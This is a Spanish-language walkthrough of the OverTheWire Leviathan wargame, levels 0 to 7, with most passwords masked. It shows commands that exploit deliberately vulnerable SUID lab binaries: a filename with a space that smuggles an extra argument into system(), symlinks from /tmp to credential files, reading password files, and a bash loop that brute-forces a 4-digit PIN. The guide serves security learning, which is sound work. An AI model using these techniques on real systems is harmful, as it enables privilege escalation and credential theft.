# 🐙 OverTheWire — Leviathan (Niveles 0 → 7)

> *"Dare you face the lord of the oceans?"*

**Leviathan** es un wargame clásico rescatado de `intruded.net` (creado originalmente por *Anders Tonfeldt*) y alojado actualmente en **OverTheWire**. No exige conocimientos previos de programación, pero introduce de forma práctica el análisis dinámico y estático de binarios en Linux, la gestión de permisos **SUID** y la manipulación de rutas y entradas.

> **Nota sobre spoilers:** Conforme a la petición oficial del servidor en el nivel final, las contraseñas reales han sido censuradas (`********`) para preservar el reto y enfocar la guía en la metodología técnica.

### 📋 Ficha Técnica del Wargame

| Atributo | Detalle |
| :--- | :--- |
| **Plataforma** | Linux / x86 (ELF 32-bit) |
| **Dificultad** | 1 / 10 |
| **Niveles** | 8 (`leviathan0` a `leviathan7`) |
| **Servidor SSH** | `leviathan.labs.overthewire.org` (Puerto `2223`) |
| **Acceso Inicial** | Usuario: `leviathan0` / Contraseña: `leviathan0` |
| **Ruta de Contraseñas** | `/etc/leviathan_pass/leviathanX` |

### 🧠 Conceptos y Herramientas Recomendadas

* **Conceptos clave:**
  * Análisis dinámico de programas (*Dynamic program analysis*)
  * Análisis estático de programas (*Static program analysis*)
  * Fundamentos de lenguaje ensamblador (*Assembly*)
* **Herramientas de análisis dinámico:** `ltrace`, `strace`, `gdb` (`gef`, `pwndbg`), `radare2`
* **Herramientas de análisis estático:** `strings`, `hexdump`, `objdump`, `ghidra`

> **Nota de aprendizaje:** Aunque Leviathan puede resolverse íntegramente mediante análisis dinámico (observando el comportamiento en ejecución con `ltrace`), la propia plataforma recomienda aprovechar estos niveles para practicar análisis estático (`objdump`, `strings`, `gdb`), ya que en wargames posteriores (como *Narnia* o *Behemoth*) o al analizar malware real no siempre es seguro o viable ejecutar el binario directamente.

---

## Tabla de Contenidos

1. [Nivel 0 → 1 (Archivos ocultos y filtrado con `grep`)](#nivel-0--1)
2. [Nivel 1 → 2 (Análisis dinámico con `ltrace` y SUID)](#nivel-1--2)
3. [Nivel 2 → 3 (Inyección de argumentos mediante `system()`)](#nivel-2--3)
4. [Nivel 3 → 4 (Comparación de cadenas con `strcmp`)](#nivel-3--4)
5. [Nivel 4 → 5 (Directorios ocultos y decodificación binaria)](#nivel-4--5)
6. [Nivel 5 → 6 (Abuso de rutas temporales con enlaces simbólicos)](#nivel-5--6)
7. [Nivel 6 → 7 (Fuerza bruta de PIN de 4 dígitos)](#nivel-6--7)
8. [Nivel 7 → End (Cierre del wargame)](#nivel-7--end)

---

## Nivel 0 → 1

### 1. Reconocimiento

Username: leviathan0
Password: leviathan0

```bash
ssh leviathan0@leviathan.labs.overthewire.org -p 2223
password: leviathan0
```

Al revisar el directorio *home* de `leviathan0`, encontramos el subdirectorio oculto `.backup` con propiedad de grupo `leviathan0`:

```bash
leviathan0@leviathan:~$ ls -la
total 24
drwxr-xr-x   3 root       root       4096 Oct 25 13:39 .
drwxr-xr-x 150 root       root       4096 Oct 25 13:40 ..
drwxr-x---   2 leviathan1 leviathan0 4096 Oct 25 13:39 .backup
-rw-r--r--   1 root       root        220 Feb 13  2026 .bash_logout
-rw-r--r--   1 root       root       3851 Oct 25 13:21 .bashrc
-rw-r--r--   1 root       root        807 Feb 13  2026 .profile
```

Dentro de `.backup/` se aloja `bookmarks.html`, un archivo de ~133 KB (`133259` bytes) con abundante contenido HTML:

```bash
leviathan0@leviathan:~$ ls -la .backup/
total 140
drwxr-x--- 2 leviathan1 leviathan0   4096 Oct 25 13:39 .
drwxr-xr-x 3 root       root         4096 Oct 25 13:39 ..
-rw-r----- 1 leviathan1 leviathan0 133259 Oct 25 13:39 bookmarks.html
```

### 2. Análisis y explotación

Filtramos el contenido del archivo buscando coincidencias con la palabra `password` mediante `grep`:

```bash
leviathan0@leviathan:~$ grep -iE "password|leviathan" .backup/bookmarks.html
<DT><A HREF="http://leviathan.labs.overthewire.org/passwordus.html | This will be fixed later, the password for leviathan1 is ********" ADD_DATE="1155384634" LAST_CHARSET="ISO-8859-1" ID="rdf:#$2wIU71">password to leviathan1</A>
```

### 3. Acceso al siguiente nivel

* **Contraseña `leviathan1`:** `********`
* **Conexión:** `ssh leviathan1@leviathan.labs.overthewire.org -p 2223`

---

## Nivel 1 → 2

### 1. Reconocimiento

Al iniciar sesión como `leviathan1`, encontramos el binario `check` con el bit **SUID** (`-r-sr-x---`) y propietario `leviathan2`:

```bash
sshpass -p ******** ssh leviathan1@leviathan.labs.overthewire.org -p 2223
leviathan1@leviathan:~$ ls -la
-r-sr-x---   1 leviathan2 leviathan1 15080 Oct 25 13:39 check
```

Con `file` confirmamos que es un ejecutable ELF de 32 bits enlazado dinámicamente (*dynamically linked*):

```bash
leviathan1@leviathan:~$ file check
check: setuid ELF 32-bit LSB executable, Intel i386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, BuildID[sha1]=f6b58bfe47f164d0908615cb96f39ed36ce1431d, for GNU/Linux 3.2.0, not stripped
```

Al probarlo con una clave aleatoria, rechaza el acceso:

```bash
leviathan1@leviathan:~$ ./check
password: 1234
Wrong password, Good Bye ...
```

### 2. Análisis

Trazamos las llamadas a funciones de biblioteca con `ltrace` para inspeccionar su comportamiento en tiempo de ejecución:

```bash
leviathan1@leviathan:~$ ltrace ./check
printf("password: ")                                         = 10
getchar(0xf7fc5320, 0xf7fc3000, 0x786573, 0x646f67password: 1234
)          = 49
getchar(0xf7fc5320, 0xf7fc3031, 0x786573, 0x646f67)          = 50
getchar(0xf7fc5320, 0xf7fc3231, 0x786573, 0x646f67)          = 51
strcmp("123", "sex")                                         = -1
puts("Wrong password, Good Bye ..."Wrong password, Good Bye ...
)                         = 29
+++ exited (status 0) +++
```

El binario lee los primeros 3 caracteres mediante `getchar()` y los compara con `"sex"` usando `strcmp()`.

### 3. Explotación

Ejecutamos `./check` directamente (sin `ltrace`, ya que `ptrace` ignora el bit SUID) e introducimos `sex` para obtener una shell con privilegios efectivos de `leviathan2`:

```bash
leviathan1@leviathan:~$ ./check
password: sex
$ whoami
leviathan2
$ cat /etc/leviathan_pass/leviathan2
********
```

### 4. Acceso al siguiente nivel

* **Contraseña `leviathan2`:** `********`
* **Conexión:** `ssh leviathan2@leviathan.labs.overthewire.org -p 2223`

---

## Nivel 2 → 3

### 1. Reconocimiento

Al iniciar sesión como `leviathan2`, encontramos el binario SUID `printfile` propiedad de `leviathan3`:

```bash
sshpass -p ******** ssh leviathan2@leviathan.labs.overthewire.org -p 2223
leviathan2@leviathan:~$ ls -la
-r-sr-x---   1 leviathan3 leviathan2 15068 Oct 25 13:39 printfile
```

Es un ejecutable ELF de 32 bits enlazado dinámicamente:

```bash
leviathan2@leviathan:~$ file printfile
printfile: setuid ELF 32-bit LSB executable, Intel i386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, BuildID[sha1]=edf95678ff2bfd80bf9c289f61a91a378c55cfb8, for GNU/Linux 3.2.0, not stripped
```

Si intentamos leer directamente la contraseña de `leviathan3`, el programa bloquea la operación:

```bash
leviathan2@leviathan:~$ ./printfile /etc/leviathan_pass/leviathan3
You cant have that file...
```

### 2. Análisis

Creamos un directorio temporal de trabajo y trazamos el comportamiento de `printfile` sobre un archivo propio (por ejemplo de nombre `levi`) usando `ltrace`:

```bash
leviathan2@leviathan:~$ mktemp -d
/tmp/tmp.k7lnmd79GI
leviathan2@leviathan:~$ chmod 777 /tmp/tmp.k7lnmd79GI
leviathan2@leviathan:~$ cd /tmp/tmp.k7lnmd79GI
leviathan2@leviathan:/tmp/tmp.k7lnmd79GI$ echo "Nice!" > levi
leviathan2@leviathan:/tmp/tmp.k7lnmd79GI$ ltrace ~/printfile levi
access("levi", 4)                                            = 0
snprintf("/bin/cat levi", 511, "/bin/cat %s", "levi")        = 13
geteuid()                                                    = 12002
geteuid()                                                    = 12002
setreuid(12002, 12002)                                       = 0
system("/bin/cat levi"Nice!
 <no return ...>
--- SIGCHLD (Child exited) ---
<... system resumed> )                                       = 0
+++ exited (status 0) +++
```

Se identifican dos vulnerabilidades encadenables:

1. `access("...", R_OK)` verifica los permisos contra el UID real (`leviathan2`), mientras que la lectura posterior se realiza con privilegios elevados (`leviathan3`).
2. `snprintf("/bin/cat %s", argv[1])` construye la cadena para `system()` sin entrecomillar ni escapar espacios en el nombre del archivo.

### 3. Explotación

Creamos un enlace simbólico llamado `file` apuntando a `/etc/leviathan_pass/leviathan3` y un archivo vacío con espacio llamado `"file levi"`. De este modo:

* `access("file levi", 4)` devuelve `0` porque ese archivo pertenece a `leviathan2`.
* `system("/bin/cat file levi")` interpreta `file` y `levi` como dos argumentos independientes, leyendo el enlace simbólico con privilegios de `leviathan3`:

```bash
leviathan2@leviathan:/tmp/tmp.k7lnmd79GI$ ln -s /etc/leviathan_pass/leviathan3 file
leviathan2@leviathan:/tmp/tmp.k7lnmd79GI$ touch "file levi"
leviathan2@leviathan:/tmp/tmp.k7lnmd79GI$ ~/printfile "file levi"
********
Nice!
```

### 4. Acceso al siguiente nivel

* **Contraseña `leviathan3`:** `********`
* **Conexión:** `ssh leviathan3@leviathan.labs.overthewire.org -p 2223`

---

## Nivel 3 → 4

### 1. Reconocimiento

Al iniciar sesión como `leviathan3`, encontramos el binario SUID `level3` propiedad de `leviathan4`:

```bash
sshpass -p ******** ssh leviathan3@leviathan.labs.overthewire.org -p 2223
leviathan3@leviathan:~$ ls -la
-r-sr-x---   1 leviathan4 leviathan3 18164 Oct 25 13:39 level3
```

Confirmamos con `file` que es un ejecutable ELF de 32 bits enlazado dinámicamente y con símbolos de depuración:

```bash
leviathan3@leviathan:~$ file level3
level3: setuid ELF 32-bit LSB executable, Intel i386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, BuildID[sha1]=02a625a3844275982ffb6d756e97e553154f9968, for GNU/Linux 3.2.0, with debug_info, not stripped
```

### 2. Análisis

Ejecutamos `ltrace` sobre `./level3` para observar la validación de la contraseña:

```bash
leviathan3@leviathan:~$ ltrace ./level3
strcmp("h0no33", "kakaka")                                   = -1
printf("Enter the password> ")                               = 20
fgets(Enter the password> 1234
"1234\n", 256, 0xf7fa35a0)                             = 0xffffd17c
strcmp("1234\n", "snlprintf\n")                              = -1
puts("bzzzzzzzzap. WRONG"bzzzzzzzzap. WRONG
)                                   = 19
+++ exited (status 0) +++
```

El programa captura la entrada con `fgets()` y la compara con `"snlprintf\n"` mediante `strcmp()`.

### 3. Explotación

Ejecutamos `./level3` directamente para conservar el bit SUID, introducimos `snlprintf` y leemos la credencial de `leviathan4`:

```bash
leviathan3@leviathan:~$ ./level3
Enter the password> snlprintf
[You've got shell]!
$ whoami
leviathan4
$ cat /etc/leviathan_pass/leviathan4
********
```

### 4. Acceso al siguiente nivel

* **Contraseña `leviathan4`:** `********`
* **Conexión:** `ssh leviathan4@leviathan.labs.overthewire.org -p 2223`

---

## Nivel 4 → 5

### 1. Reconocimiento

Al iniciar sesión como `leviathan4`, encontramos el subdirectorio oculto `.trash` y dentro de él el binario SUID `bin` propiedad de `leviathan5`:

```bash
sshpass -p ******** ssh leviathan4@leviathan.labs.overthewire.org -p 2223
leviathan4@leviathan:~$ ls -la
dr-xr-x---   2 root leviathan4 4096 Oct 25 13:39 .trash
leviathan4@leviathan:~$ ls -la .trash/
-r-sr-x--- 1 leviathan5 leviathan4 14936 Oct 25 13:39 bin
```

Confirmamos el tipo de archivo con `file`:

```bash
leviathan4@leviathan:~$ file .trash/bin
.trash/bin: setuid ELF 32-bit LSB executable, Intel i386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, BuildID[sha1]=12f7352f9149ab6f2b4f5fb16967bdfa029c1e70, for GNU/Linux 3.2.0, not stripped
```

### 2. Análisis y explotación

Al ejecutar `.trash/bin`, devuelve una cadena codificada en binario (8 bits por carácter):

```bash
leviathan4@leviathan:~$ cd .trash/
leviathan4@leviathan:~/.trash$ ./bin
01000010 01110101 01100010 00111001 01100111 01011010 00110011 01000010 01000111 01010101 00001010
```

Decodificamos la salida por tubería convirtiendo cada grupo binario a ASCII mediante Python en una sola línea:

```bash
leviathan4@leviathan:~/.trash$ ./bin | python3 -c 'import sys; print("".join(chr(int(b, 2)) for b in sys.stdin.read().split()), end="")'
********
```

### 3. Acceso al siguiente nivel

* **Contraseña `leviathan5`:** `********`
* **Conexión:** `ssh leviathan5@leviathan.labs.overthewire.org -p 2223`

---

## Nivel 5 → 6

### 1. Reconocimiento

Al iniciar sesión como `leviathan5`, encontramos el binario SUID `leviathan5` propiedad de `leviathan6`:

```bash
sshpass -p ******** ssh leviathan5@leviathan.labs.overthewire.org -p 2223
leviathan5@leviathan:~$ ls -la
-r-sr-x---   1 leviathan6 leviathan5 15140 Oct 25 13:39 leviathan5
```

Confirmamos con `file` que es un ejecutable ELF de 32 bits enlazado dinámicamente:

```bash
leviathan5@leviathan:~$ file leviathan5
leviathan5: setuid ELF 32-bit LSB executable, Intel i386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, BuildID[sha1]=78e1dc27ee31ed8e9b0ec58101923995bf164b97, for GNU/Linux 3.2.0, not stripped
```

### 2. Análisis

Al ejecutarlo, indica que no encuentra `/tmp/file.log`. Trazamos con `ltrace` para verificar cómo abre dicho archivo:

```bash
leviathan5@leviathan:~$ ltrace ~/leviathan5
fopen("/tmp/file.log", "r")                                  = nil
puts("Cannot find /tmp/file.log"Cannot find /tmp/file.log
)                            = 26
exit(-1 <no return ...>
+++ exited (status 255) +++
```

El programa abre `/tmp/file.log` directamente con `fopen()` bajo los privilegios efectivos de `leviathan6` y muestra su contenido.

### 3. Explotación

Creamos un enlace simbólico en `/tmp/file.log` apuntando hacia `/etc/leviathan_pass/leviathan6` (aunque el listado de `/tmp` esté restringido, el directorio permite crear entradas) y ejecutamos `~/leviathan5`:

```bash
leviathan5@leviathan:~$ cd /tmp
leviathan5@leviathan:/tmp$ ln -s /etc/leviathan_pass/leviathan6 file.log
leviathan5@leviathan:/tmp$ ~/leviathan5
********
```

### 4. Acceso al siguiente nivel

* **Contraseña `leviathan6`:** `********`
* **Conexión:** `ssh leviathan6@leviathan.labs.overthewire.org -p 2223`

---

## Nivel 6 → 7

### 1. Reconocimiento

Al iniciar sesión como `leviathan6`, encontramos el binario SUID `leviathan6` propiedad de `leviathan7`:

```bash
sshpass -p ******** ssh leviathan6@leviathan.labs.overthewire.org -p 2223
leviathan6@leviathan:~$ ls -la
-r-sr-x---   1 leviathan7 leviathan6 15032 Oct 25 13:39 leviathan6
```

Es un ejecutable ELF de 32 bits enlazado dinámicamente:

```bash
leviathan6@leviathan:~$ file leviathan6
leviathan6: setuid ELF 32-bit LSB executable, Intel i386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, BuildID[sha1]=87831bb8819038ce4be38a7d795f289582f78756, for GNU/Linux 3.2.0, not stripped
```

### 2. Análisis

Al ejecutarlo sin argumentos solicita un código numérico de 4 dígitos, y con `ltrace` observamos que convierte el parámetro mediante `atoi()`:

```bash
leviathan6@leviathan:~$ ./leviathan6
usage: ./leviathan6 <4 digit code>
leviathan6@leviathan:~$ ltrace ./leviathan6 1234
atoi(0xffffd534, 0xf7fc3000, 0, 0)                           = 1234
puts("Wrong"Wrong
)                                                = 6
+++ exited (status 0) +++
```

### 3. Explotación

Dado que el espacio de búsqueda es reducido (`0000`–`9999`), realizamos fuerza bruta con un bucle en Bash mostrando el progreso en tiempo real:

```bash
leviathan6@leviathan:~$ for PIN in {0000..9999}; do printf "Probando PIN: %s\r" "$PIN"; ./leviathan6 "$PIN" &>/dev/null; done
```

El PIN correcto resulta ser `7123`, abriendo una shell interactiva como `leviathan7`. Para cerrarlo usamos `exit`. Ahora ejecutamos el binario directamente con ese código y leemos la última contraseña:

```bash
leviathan6@leviathan:~$ ./leviathan6 7123
$ whoami
leviathan7
$ cat /etc/leviathan_pass/leviathan7
********
```

### 4. Acceso al siguiente nivel

* **Contraseña `leviathan7`:** `********`
* **Conexión:** `ssh leviathan7@leviathan.labs.overthewire.org -p 2223`

---

## Nivel 7 → End

### 1. Reconocimiento y cierre

Al conectarnos como `leviathan7`, encontramos el archivo `CONGRATULATIONS` en su directorio *home*:

```bash
sshpass -p ******** ssh leviathan7@leviathan.labs.overthewire.org -p 2223
leviathan7@leviathan:~$ ls -la
-r--r-----   1 leviathan7 leviathan7  178 Oct 25 13:39 CONGRATULATIONS
```

Al mostrar su contenido se confirma la finalización de todos los niveles de **Leviathan**:

```bash
leviathan7@leviathan:~$ cat CONGRATULATIONS
Well Done, you seem to have used a *nix system before, now try something more serious.
(Please don't post writeups, solutions or spoilers about the games on the web. Thank you!)
```
